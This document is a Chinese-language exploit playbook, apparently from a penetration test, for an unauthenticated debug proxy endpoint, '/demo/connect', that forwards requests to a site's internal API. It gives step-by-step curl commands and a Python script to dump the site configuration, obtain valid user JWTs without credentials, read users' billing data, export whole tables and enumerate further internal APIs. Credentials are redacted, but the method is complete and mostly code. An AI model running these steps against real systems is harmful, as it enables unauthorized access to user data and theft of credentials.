# /demo/connect 未认证内网 API 代理（vuln_class: server-side request validation）

## 0. 一句话原理
生产环境残留的调试控制器：前端只给「相对 API 路径 + 参数字典」，服务端自己拼
`http://<内网IP>:<PORT>/api/<url>`，用服务端持有的合法签名/加密信封发起调用，
再把解密结果回显给请求者。=> 匿名者获得内网内部 API 的完整数据面。

## 1. 前置条件
- `/demo/connect` 对外可达（本例 openresty/1.21.4.3 反代到 PHP）。
- 无需账号、Cookie、Authorization、CSRF token。
- 服务端持有内网 API 的签名密钥，故不需要攻击者复现签名算法。
- 调试开关若开启（Xdebug），响应里会直接回显拼接出的内网 URL，可用来确认
  内网映射关系与真实端口（比端口扫描可靠）。

## 2. 参数约定
| 参数 | 含义 |
|---|---|
| `url` | 内网 API 的相对路径，`/` 需 URL 编码为 `%2F`（如 `config%2Fbase`、`user%2FcheckUser`、`topic%2Flist`）|
| `passData[<k>]` | 透传给内网 API 的参数，如 `passData[site]=1`（租户/站点 id）、`passData[token]`、`passData[id]` |

## 3. 复现步骤
### 3.1 确认代理能力 + 拿到内网基址
```bash
curl -sS --compressed "http://<HOST>/demo/connect?url=config%2Fbase&passData%5Bsite%5D=1"
```
期望：HTTP 200；响应中同时出现
- Xdebug 回显：`Demo.php:<line>: string 'http://<内网IP>:<PORT>/api/config/base'`（说明真实外发目标）
- 解密后的整站配置明文（`site_name`、静态源、域名、支付参数等）

### 3.2 零凭证取真实用户资料 + 现场签发 JWT
```bash
curl -sS --compressed "http://<HOST>/demo/connect?url=user%2FcheckUser&passData%5Bsite%5D=1"
```
期望明文数组形如：
```
Array ( [id] => <uid> [username] => <手机号/账号> [token] => <REDACTED:JWT> )
```
注意：token 每次请求现场签发，有效期短，需紧接着用。

### 3.3 用签发的 JWT 读该用户私有数据（验证真有效）
```bash
curl -sS --compressed "http://<HOST>/demo/connect?url=user%2Fbill\
&passData%5Bsite%5D=1\
&passData%5Btoken%5D=<REDACTED:JWT>\
&passData%5Bid%5D=<uid>"
```
期望：解密出该用户购买/账单流水等非空数组（空数组 = token 未带上或已过期）。

### 3.4 整表导出（数据面）
```bash
curl -sS --compressed -o topic_list.html \
  "http://<HOST>/demo/connect?url=topic%2Flist&passData%5Bsite%5D=1"
grep -c '\[id\] =>' topic_list.html     # 本例 175 条，响应约 2.2MB
```
大响应不要直接打屏；落盘后按 `[id] =>` 计数，说明是一次完整列表导出而非单条。

## 4. 判据（怎么算打成功）
- 必须同时满足：`url=` 里放的是**相对路径**，但返回的数据属于内网服务（配置/表/用户资料），
  即「请求这个 Web 前端，返回的却是内部 API 的数据」。
- Xdebug 行里的 URL 是内网网段（本例 172.247.x.x）→ 直接证明是服务端发起的内部调用。
- 签发的 JWT 能被后续 `user/*` 接口接受 → 证明不仅是读，还拿到了可用凭据。

## 5. 已证否 / 边界（别浪费时间）
- `user/userDetails` 不带 token → 空数组（该接口需要 token，不是无脑全开放）。
- 伪造 `alg=none` 的 JWT → 被拒（签名是真的 HS256，不能自己造）。
- `topic/detail` 的 id 传 `280`、`280'`、`280 and 1=2` → 解密结果完全一致，
  **无 SQL 分叉**，不要把这个代理点当注入点。
- 只读面（config/list）无需 token；写面（下单、改资料）需要 `checkUser` 签发的 token，
  且不要在生产上执行写操作。

## 6. 通用取数脚本
```python
#!/usr/bin/env python3
# 用法:
#   TARGET=http://<HOST> SITE_ID=1 python3 demo_connect_internal_api_proxy.py config/base
#   TARGET=http://<HOST> python3 demo_connect_internal_api_proxy.py user/checkUser
#   TARGET=http://<HOST> python3 demo_connect_internal_api_proxy.py topic/list -o out.html
import os, re, sys, urllib.parse, urllib.request

BASE = os.environ.get("TARGET", "http://<HOST>").rstrip("/")
SITE = os.environ.get("SITE_ID", "1")

def call(api_path, extra=None):
    params = {"url": api_path, "passData[site]": SITE}
    for k, v in (extra or {}).items():
        params["passData[%s]" % k] = v
    url = BASE + "/demo/connect?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, headers={
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept": "*/*", "Accept-Language": "zh-CN,zh;q=0.9",
    })
    body = urllib.request.urlopen(req, timeout=60).read().decode("utf-8", "replace")
    return url, body

if __name__ == "__main__":
    argv = sys.argv[1:]
    out = None
    if "-o" in argv:
        i = argv.index("-o"); out = argv[i + 1]; argv = argv[:i] + argv[i + 2:]
    api = argv[0] if argv else "config/base"
    url, body = call(api)
    m = re.search(r"Demo\.php:\d+:\s*string\s*'([^']+)'", body)
    if m:
        sys.stderr.write("[*] 服务端实际外发: %s\n" % m.group(1))
    sys.stderr.write("[*] request: %s\n[*] len=%d\n" % (url, len(body)))
    if out:
        open(out, "w", encoding="utf-8").write(body)
        ids = len(re.findall(r"\[id\] =>", body))
        sys.stderr.write("[*] saved %s, [id]=> count=%d\n" % (out, ids))
    else:
        print(body[:4000])
```

## 7. 顺手可做的横向
同一个 `url=` 换成其它相对路径即可枚举内部 API（本例已验证 `config/*`、`topic/*`、`user/*`）；
若返回 404 但 Xdebug 仍打印构造 URL，说明路径不对而非代理失效，可据 Xdebug 行调整。

## 8. 脱敏说明
用户手机号、JWT 等真实凭据已替换为 `<REDACTED>`，复现时由目标现场返回。
